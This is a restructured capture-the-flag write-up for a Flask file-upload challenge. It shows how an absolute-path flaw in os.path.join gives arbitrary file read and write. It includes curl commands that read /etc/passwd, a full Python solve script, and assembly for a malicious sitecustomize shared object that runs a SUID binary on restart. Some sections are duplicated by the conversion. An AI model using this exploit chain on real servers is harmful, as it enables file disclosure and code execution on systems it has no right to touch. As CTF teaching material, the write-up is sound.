# File Upload - Write-up (42 solves)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B992AE91CFC7A0FD`
> Repository: quocbao210/UofTCTF-2026-WriteUp
> Original path: UofTCTF/Misc/File Upload/WRITEUP.md
> Source: https://github.com/quocbao210/UofTCTF-2026-WriteUp/blob/2fa6a29f1e60a85bdb174d9b7f10e5648166675d/UofTCTF/Misc/File%20Upload/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** UofTCTF
**Difficulty:** 

## Description

The real flag is stored in a file that the web server cannot read directly: /flag.txt is owned by root and set to mode 0400 (root-only). The Flask app runs as a non-root user, so reading /flag.txt normally fails. To still make the challenge solvable, there is a hidden helper binary: /catflag is SUID root (mode 4755) and prints /flag.txt. The intended “puzzle” is: find a way to execute /catflag, even though the web app is unprivileged. The web app also tries to block obvious attacks with a naive filter: It rejects filenames containing .. (to stop ../ traversal) It rejects filenames containing .p (to stop uploading/reading Python files like app.py, sitecustomize.py, etc.) The trick is that both filters are incomplete.

## Concept

The real flag is stored in a file that the web server cannot read directly: /flag.txt is owned by root and set to mode 0400 (root-only). The Flask app runs as a non-root user, so reading /flag.txt normally fails. To still make the challenge solvable, there is a hidden helper binary: /catflag is SUID root (mode 4755) and prints /flag.txt. The intended “puzzle” is: find a way to execute /catflag, even though the web app is unprivileged. The web app also tries to block obvious attacks with a naive filter: It rejects filenames containing .. (to stop ../ traversal) It rejects filenames containing .p (to stop uploading/reading Python files like app.py, sitecustomize.py, etc.) The trick is that both filters are incomplete.

## Objective

Reproduce the documented solution for File Upload - Write-up (42 solves) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Key bug #1: Arbitrary file read (LFI) via absolute paths
- Key bug #1: Arbitrary file read (LFI) via absolute paths (command 2)
- Proof (read `/etc/passwd`)
- Key bug #2: Arbitrary file write via absolute upload filenames

## Tools

curl, python, file

## Phases

### analysis: Key bug #1: Arbitrary file read (LFI) via absolute paths

The app builds a path like this: But in Python, if filename starts with /, it becomes an absolute path and os.path.join ignores the uploads/ prefix. So filename=/etc/passwd becomes:

```py
file_path = os.path.join("uploads", filename)
```

### analysis: Key bug #1: Arbitrary file read (LFI) via absolute paths (command 2)

The app builds a path like this: But in Python, if filename starts with /, it becomes an absolute path and os.path.join ignores the uploads/ prefix. So filename=/etc/passwd becomes:

```py
os.path.join("uploads", "/etc/passwd") == "/etc/passwd"
```

### analysis: Proof (read `/etc/passwd`)

You get the contents of /etc/passwd back in the HTML response.

```bash
curl -sk -X POST https://fileupload-e7cb486bb3fd8aaa.chals.uoftctf.org/read \
  -d 'filename=/etc/passwd'
```

### exploitation: Key bug #2: Arbitrary file write via absolute upload filenames

Uploads are saved like this: Same problem: if you upload with a filename that starts with /, you can write anywhere the process has permission.

```py
save_path = os.path.join("uploads", file.filename)
file.save(save_path)
```

### analysis: Proof (write to `/tmp`)

Then read it back:

```bash
curl -sk https://fileupload-e7cb486bb3fd8aaa.chals.uoftctf.org/upload \
  -F 'file=@-;filename=/tmp/hello.txt' <<< 'hello from CTF'
```

### analysis: Proof (write to `/tmp`) (command 2)

Then read it back:

```bash
curl -sk -X POST https://fileupload-e7cb486bb3fd8aaa.chals.uoftctf.org/read \
  -d 'filename=/tmp/hello.txt'
```

### analysis: Understanding the runtime (using LFI)

We want to execute /catflag, but there is no “run command” endpoint. So we need to turn the arbitrary file write into code execution. One helpful file to read is /app/app.sh: It shows the server does: 1. cd /tmp 2. python3 -m venv venv_flask (virtualenv at /tmp/venv_flask) 3. install Flask into that venv 4. run the app with that venv’s Python You can also confirm the venv exists:

```bash
curl -sk -X POST https://fileupload-e7cb486bb3fd8aaa.chals.uoftctf.org/read \
  -d 'filename=/app/app.sh'
```

**Expected:** shows the server does: 1.

### analysis: Understanding the runtime (using LFI) (command 2)

We want to execute /catflag, but there is no “run command” endpoint. So we need to turn the arbitrary file write into code execution. One helpful file to read is /app/app.sh: It shows the server does: 1. cd /tmp 2. python3 -m venv venv_flask (virtualenv at /tmp/venv_flask) 3. install Flask into that venv 4. run the app with that venv’s Python You can also confirm the venv exists:

```bash
curl -sk -X POST https://fileupload-e7cb486bb3fd8aaa.chals.uoftctf.org/read \
  -d 'filename=/tmp/venv_flask/pyvenv.cfg'
```

**Expected:** shows the server does: 1.

### flag_recovery: Step 3 — Read the flag from `/tmp/flag`

After restart, your sitecustomize runs /catflag > /tmp/flag. Now just:

```bash
curl -sk -X POST https://fileupload-e7cb486bb3fd8aaa.chals.uoftctf.org/read \
  -d 'filename=/tmp/flag'
```

### exploitation: “One-button” solve script (Python)

This script: uploads the .so triggers a restart using a few streaming requests polls until /tmp/flag exists

```py
import re
import time
import requests
from pathlib import Path

BASE = "https://fileupload-e7cb486bb3fd8aaa.chals.uoftctf.org"
VERIFY_TLS = False  # CTF infra often uses a self-signed cert

SO_LOCAL = Path("sitecustomize.cpython-312-x86_64-linux-gnu.so")
SO_REMOTE = "/tmp/venv_flask/lib/python3.12/site-packages/sitecustomize.cpython-312-x86_64-linux-gnu.so"
BIG_FILE = "/usr/local/lib/libpython3.12.so.1.0"

def read_file(path: str) -> str | None:
    r = requests.post(f"{BASE}/read", data={"filename": path}, verify=VERIFY_TLS, timeout=10)
    if r.status_code != 200:
        return None
    m = re.search(r"(.*?)", r.text, flags=re.S)
    return m.group(1) if m else ""

def upload_file(remote_path: str, data: bytes) -> None:
    r = requests.post(
        f"{BASE}/upload",
        files={"file": (remote_path, data)},
        verify=VERIFY_TLS,
        timeout=20,
    )
    r.raise_for_status()

def main():
    so_bytes = SO_LOCAL.read_bytes()
    upload_file(SO_REMOTE, so_bytes)

    # Trigger a restart by opening a few streaming reads of a big file.
    s = requests.Session()
    for _ in range(3):
        try:
            s.post(f"{BASE}/read", data={"filename": BIG_FILE}, verify=VERIFY_TLS, stream=True, timeout=10)
        except Exception:
            pass

    # Wait for restart + payload to run
    for _ in range(120):
        flag = read_file("/tmp/flag")
        if flag and "<REDACTED_FLAG>" in flag:
            print(flag.strip())
            return
        time.sleep(2)

    raise SystemExit("Flag not found (try re-running).")

if __name__ == "__main__":
    main()
```

### analysis: Building the malicious `.so` (no Python headers needed)

If you have as + ld (binutils), you can build an extension module without installing python3-dev. Create sitecustomize.S: Build it: Now you can run the solve script (or upload it manually).

```asm
.section .rodata
cmd:
    .string \"/catflag > /tmp/flag\"
name:
    .string \"sitecustomize\"

    .section .data
    .align 8
moduledef:
    # PyModuleDef_Base (40 bytes): PyObject_HEAD (16) + m_init (8) + m_index (8) + m_copy (8)
    .quad 0
    .quad 0
    .quad 0
    .quad 0
    .quad 0
    # PyModuleDef fields
    .quad name   # m_name
    .quad 0      # m_doc
    .quad -1     # m_size
    .quad 0      # m_methods
    .quad 0      # m_slots
    .quad 0      # m_traverse
    .quad 0      # m_clear
    .quad 0      # m_free

    .text
    .globl PyInit_sitecustomize
    .type PyInit_sitecustomize, @function
PyInit_sitecustomize:
    push %rbp
    mov %rsp, %rbp

    lea cmd(%rip), %rdi
    call system@PLT

    lea moduledef(%rip), %rdi
    mov $1013, %esi        # sys.api_version for CPython 3.12
    call PyModule_Create2@PLT

    pop %rbp
    ret
    .size PyInit_sitecustomize, .-PyInit_sitecustomize

    .section .note.GNU-stack,\"\",@progbits
```

### analysis: Building the malicious `.so` (no Python headers needed) (command 2)

If you have as + ld (binutils), you can build an extension module without installing python3-dev. Create sitecustomize.S: Build it: Now you can run the solve script (or upload it manually).

```bash
as --64 -o sitecustomize.o sitecustomize.S
ld -shared -o sitecustomize.cpython-312-x86_64-linux-gnu.so sitecustomize.o
```

## Source

- Repository: `quocbao210/UofTCTF-2026-WriteUp`
- Path: `UofTCTF/Misc/File Upload/WRITEUP.md`
- Commit: `2fa6a29f1e60a85bdb174d9b7f10e5648166675d`
- URL: https://github.com/quocbao210/UofTCTF-2026-WriteUp/blob/2fa6a29f1e60a85bdb174d9b7f10e5648166675d/UofTCTF/Misc/File%20Upload/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
